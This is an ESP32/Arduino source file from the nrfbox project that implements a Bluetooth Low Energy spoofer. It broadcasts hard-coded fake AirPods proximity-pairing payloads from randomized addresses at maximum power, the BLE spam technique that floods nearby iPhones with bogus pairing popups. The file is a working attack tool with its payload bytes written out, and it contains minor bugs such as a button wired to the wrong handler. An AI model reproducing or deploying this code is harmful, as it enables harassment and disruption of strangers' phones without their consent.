/* ____________________________
   This software is licensed under the MIT License:
   https://github.com/cifertech/nrfbox
   ________________________________________ */

#include <Arduino.h> 
#include "spoofer.h"

extern U8G2_SSD1306_128X64_NONAME_F_HW_I2C u8g2;
extern Adafruit_NeoPixel pixels;

BLEAdvertising *pAdvertising;  
std::string devices_uuid = "00003082-0000-1000-9000-00805f9b34fb";

const int deviceTypeNextPin = 27; 
const int deviceTypePrevPin = 25; 
const int advTypeNextPin = 33;    
const int advControlPin = 26;     

uint32_t delayMillisecond = 1000;
unsigned long lastDebounceTime = 0;
unsigned long debounceDelay = 500; 

bool isAdvertising = true; 

int deviceType = 1;
int advType = 1;
int attack_state = 1;
int device_choice = 0;
int device_index = 0;

// Payload data (AirPods / Beats spoof list)
const uint8_t DEVICES[][31] = {
  {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x02,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00},
  {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x0e,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00},
  {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x0a,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00},
  {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x0f,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00},
  {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x13,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00}
  // Add more if needed...
};

BLEAdvertisementData getAdvertismentData() {
  BLEAdvertisementData oAdvertisementData = BLEAdvertisementData();

  if (device_choice == 0) {
    // ✅ FIX: use raw bytes (no std::string)
    oAdvertisementData.addData((char*)DEVICES[device_index], 31);
  }

  int adv_type_choice = random(3);
  if (adv_type_choice == 0) {
    pAdvertising->setAdvertisementType(ADV_TYPE_IND);
  } else if (adv_type_choice == 1) {
    pAdvertising->setAdvertisementType(ADV_TYPE_SCAN_IND);
  } else {
    pAdvertising->setAdvertisementType(ADV_TYPE_NONCONN_IND);
  }

  return oAdvertisementData;
}

void updateDisplay() {
  u8g2.clearBuffer();
  u8g2.setFont(u8g2_font_profont11_tf);
  u8g2.drawStr(0, 10, "Device:");
  int x = 0;
  int y = 25;

  switch (deviceType) {
    case 1: u8g2.drawStr(x, y, "[ Airpods ]"); break;
    case 2: u8g2.drawStr(x, y, "[ Airpods Pro ]"); break;
    case 3: u8g2.drawStr(x, y, "[ Airpods Max ]"); break;
    case 4: u8g2.drawStr(x, y, "[ Airpods Gen 2 ]"); break;
    case 5: u8g2.drawStr(x, y, "[ Airpods Gen 3 ]"); break;
    default: u8g2.drawStr(x, y, "[ Unknown ]"); break;
  }

  u8g2.drawStr(0, 45, "Adv Type:");
  switch (advType) {
    case 1: u8g2.drawStr(60, 45, "IND"); break;
    case 2: u8g2.drawStr(60, 45, "SCAN"); break;
    case 3: u8g2.drawStr(60, 45, "NONCONN"); break;
  }

  u8g2.drawStr(0, 60, "Advertising:");
  u8g2.setCursor(80, 60);
  u8g2.print(isAdvertising ? "Disable" : "Active");
  u8g2.sendBuffer();
}

void setAdvertisingData() {
  device_choice = 0;
  device_index = deviceType - 1;
  attack_state = 1;
  updateDisplay();
}

void handleButtonPress(int pin, void (*callback)()) {
  if (digitalRead(pin) == LOW) {
    unsigned long currentTime = millis();
    if (currentTime - lastDebounceTime > debounceDelay) {
      callback();
      lastDebounceTime = currentTime;
      delay(300);
    }
  }
}

void changeDeviceTypeNext() {
  deviceType++;
  if (deviceType > 5) deviceType = 1;
  Serial.println("Device Type Next: " + String(deviceType));
  setAdvertisingData();
}

void changeDeviceTypePrev() {
  deviceType--;
  if (deviceType < 1) deviceType = 5;
  Serial.println("Device Type Prev: " + String(deviceType));
  setAdvertisingData();
}

void toggleAdvertising() {
  isAdvertising = !isAdvertising;

  if (!isAdvertising) {
    pAdvertising->stop();
    Serial.println("Advertising stopped.");
    updateDisplay();
    return;
  }

  if (attack_state == 1) {
    esp_bd_addr_t dummy_addr;
    for (int i = 0; i < 6; i++) {
      dummy_addr[i] = random(256);
      if (i == 0) dummy_addr[i] |= 0xF0;
    }

    BLEAdvertisementData oAdvertisementData = getAdvertismentData();
    pAdvertising->setDeviceAddress(dummy_addr, BLE_ADDR_TYPE_RANDOM);
    // ✅ FIX: use BLEUUID for service UUID
    pAdvertising->addServiceUUID(BLEUUID(devices_uuid.c_str()));
    pAdvertising->setAdvertisementData(oAdvertisementData);

    pAdvertising->setMinInterval(0x20);
    pAdvertising->setMaxInterval(0x20);
    pAdvertising->start();

    delay(delayMillisecond);
    pAdvertising->stop();
  }

  Serial.println("Advertising started.");
  updateDisplay();
}

void spooferSetup() {
  pinMode(deviceTypeNextPin, INPUT_PULLUP);
  pinMode(deviceTypePrevPin, INPUT_PULLUP);
  pinMode(advTypeNextPin, INPUT_PULLUP);
  pinMode(advControlPin, INPUT_PULLUP);

  BLEDevice::init("AirPods 69");
  esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, ESP_PWR_LVL_P9);
  BLEServer *pServer = BLEDevice::createServer();
  pAdvertising = pServer->getAdvertising();

  esp_bd_addr_t null_addr = {0xFE, 0xED, 0xC0, 0xFF, 0xEE, 0x69};
  pAdvertising->setDeviceAddress(null_addr, BLE_ADDR_TYPE_RANDOM);

  updateDisplay();
  delay(500);
}

void spooferLoop() {
  handleButtonPress(deviceTypeNextPin, changeDeviceTypeNext);
  handleButtonPress(deviceTypePrevPin, changeDeviceTypePrev);
  handleButtonPress(advTypeNextPin, changeDeviceTypeNext);
  handleButtonPress(advControlPin, toggleAdvertising);
  delay(50);
}
